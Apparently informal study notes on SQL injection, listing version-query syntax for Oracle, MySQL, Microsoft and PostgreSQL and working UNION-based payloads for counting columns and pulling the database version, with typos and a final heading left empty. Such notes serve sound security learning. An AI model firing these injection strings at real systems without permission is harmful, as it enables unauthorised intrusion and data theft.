# Examining the database in SQL injection attacks

To exploit SQL injection vulnerabilities, it's often necessary to find information about the database. This includes:

- The type and version of the database software.
- The tables and columns that the database contains.

## Querying the database type and version

- Database type 	Query
Microsoft, MySQL	SELECT @@version
Oracle	            SELECT * FROM v$version
PostgreSQL	        SELECT version()

Oracle	     SELECT banner FROM v$version
             SELECT version FROM v$instance
Microsoft	 SELECT @@version
PostgreSQL	 SELECT version()
MySQL	     SELECT @@version

For this do the UNION attack by first chek how many columns there are present like if thre are two columns sp  -->  ' UNION SELECT banner, NULL FROM v$version--
This will give the version of the database in response

## SQL injection attack, querying the database type and version on MySQL and Microsoft

' ORDER BY 1....ORDER BY 2......500 INTERNAL SERVER ERROR  -->  meaning 2 columns

' UNION SELECT 'a', 'a'#  -->  meaning both columns have type string

' UNION SELECT version(), 'a'#  -->  in this '#' is to comment out the rest of the query 

## Listing the contents of the database

